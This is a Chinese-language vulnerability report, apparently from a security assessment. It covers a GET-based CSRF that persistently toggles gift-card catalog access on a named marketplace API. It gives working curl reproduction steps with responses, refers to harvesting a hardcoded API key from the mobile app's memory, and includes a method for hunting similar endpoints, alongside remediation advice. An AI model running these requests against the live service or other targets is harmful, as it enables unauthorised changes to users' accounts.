# marketplace-api：GET 型「开关」接口实现账号持久状态改写（无 CSRF token）

## 一句话
`GET /app/api/v1/app/settings/giftcards-full-access-toggle/{true|false}` 用 GET 完成服务端账号属性 `fullGiftcardsAccess` 的持久改写：无 CSRF token、无 `X-Requested-With` 校验、无二次确认、无 POST 语义；重登后仍生效，并把礼品卡目录 `pagination.totalElements` 从 34（false）真实拉到 360（true）。属 GET 型状态改写 / CSRF 面（CWE-352 + CWE-650），medium。

## 前置条件
1. 网关 `X-API-Key`：移动端 App 硬编码（可用 dart-heap 明文收割，见知识库 `flutter-dart-heap-plaintext-apikey-harvest-gate-oracle`）。
2. 任一账号的 Bearer access token：自建账号即可完成验证；实际攻击场景为受害者登录态。
3. `curl --noproxy '*'` 直连 —— 本机配置了代理时请求会被改写为 403/代理页，是最常见的假阴性。

```
BASE=https://marketplace-api.oneplace-platform.com/app/api/v1
KEY='<X-API-Key>'
AT='<access token>'
```

## 复现步骤

### 0. 基线：确认属性为 false
```bash
curl -s --noproxy '*' -X POST "$BASE/auth/login" \
  -H "X-API-Key: $KEY" -H 'Content-Type: application/json' \
  -d '{"email":"<YOUR_EMAIL>","password":"<PASSWORD>","deviceInfo":"artex-validate","appVersion":"1.3.0"}'
```
→ HTTP 200，`data.fullGiftcardsAccess=false`（同账号历史该字段恒为 false）。

### 1. 纯 GET 完成改写
```bash
curl -s --noproxy '*' -i \
  "$BASE/app/settings/giftcards-full-access-toggle/true" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT"
```
→ HTTP 200 / 156B
```json
{"code":"200","reason":"SUCCESS","status":"Success","message":"Operation completed successfully"}
```
全程无 CSRF token、无 `X-Requested-With`、无二次确认；方法是 GET 而不是 POST/PUT。

### 2. 证明持久化（重登回读）
重新执行步骤 0 的 login（同账号）→ HTTP 200 / 1049B，`data.fullGiftcardsAccess=true`、`accountId` 不变。
→ 属性写入了服务端账号，不是会话内回显。

### 3. 证明真实作用于业务查询（可量化）
```bash
curl -s --noproxy '*' "$BASE/reloadly/gift-cards?page=0&size=50" \
  -H "X-API-Key: $KEY" -H "Authorization: Bearer $AT"
```
| toggle | HTTP | 体积 | giftCardProduct | pagination.totalElements |
|---|---|---|---|---|
| true  | 200 | 33493B | 50 条 | **360** |
| false | 200 | 32327B | 34 条 | **34** |

先 `GET .../giftcards-full-access-toggle/false`（200）再取目录即回到 34，再切 true 又回 360 —— 双向可复现，证明该 GET 直接决定服务端目录查询维度。

### 4. 界定门槛（决定危害上限）
```bash
curl -s --noproxy '*' -i "$BASE/app/settings/giftcards-full-access-toggle/true" -H "X-API-Key: $KEY"
```
→ HTTP 401 / 174B
```json
{"error":"Unauthorized","message":"Access token is required. Please include 'Authorization: Bearer <token>' header"}
```
不能匿名调用；必须借受害者登录态。因此定性为 **GET 型状态改写 + CSRF 面**，而不是匿名越权。

### 5. 访问控制边界
路径参数只有 `toggle`，DTO 里没有 accountId —— 只能改自己账号，不能横向改他人，别夸大。
尝试借此影响支付/下单无果（`create-order` 仍 503 / 180B），切换本身无资金动作。

### 6. 附带发现（非漏洞）
`GET /app/api/v1/app/settings/giftcards-full-access-request` → 200 / 368B，仅返回开通说明文案（"By enabling the full gift card catalog, you will see all gift cards available on the platform..."），纯读，不产生申请记录。

## 判据速查
- 200 + `SUCCESS` 只是必要条件，**必须**重登回读属性翻转；
- **必须**再取一次列表接口比对 `pagination.totalElements`，证明影响力落到业务查询；
- 去掉 Bearer 重放：401 → CSRF 型（需受害者登录态，medium 上限）；若 200 → 匿名状态改写，可上调 high/critical。

## 失败常见原因
- 没加 `--noproxy '*'`：本机代理返回 403/代理页，误判接口不通（本目标最常见假阴性）。
- 只看到 200 就收工：可能是空回显；不重登回读会误报。
- 用改后的 token 去测"持久化"：必须重新 login 拿新 token 才看得出属性变更。
- 打错前缀：业务前缀是 `/app/api/v1`，不是 `/v1`；缺 X-API-Key 会先被网关挡掉。
- key-only 401 时别急着否掉：这正好说明需要受害者登录态，是定性依据而不是失败。

## 影响
- 受害者登录态下，任意第三方页面/邮件/IM 里一个 GET（图片/链接触发）即可静默把账号礼品卡可见范围从受限目录（34）切到全量目录（360），也可反向关回受限目录，属对账号配置的非预期修改。
- 是"获卡链路"的前置操作：把账号打开到全量目录后可配合其它下单缺陷扩大影响面；当前未直接造成资金损失。

## 修复建议
1. 改 `POST/PUT /app/api/v1/app/settings/giftcards-full-access`，toggle 走请求体，旧 GET 路由下线或 405。
2. 所有状态改写接口加 CSRF 防护：双提交 cookie 或自定义头（`X-CSRF-Token` / `X-Requested-With`），要求 `Content-Type: application/json`；Bearer 场景校验 `Origin/Referer`。
3. 属性变更记审计日志（谁/何时/IP/UA），并对短时间反复切换限流。

## 通用找法（同类目标）
在 OpenAPI/前端产物里 `grep -E '/toggle/|/enable|/switch|/activate'`，挑「方法标注 get + 路径参数为布尔值」的端点，按上述 0→4 五步验证（基线 → GET 改写 → 重登回读 → 列表总量比对 → 去掉 Bearer 界定门槛）。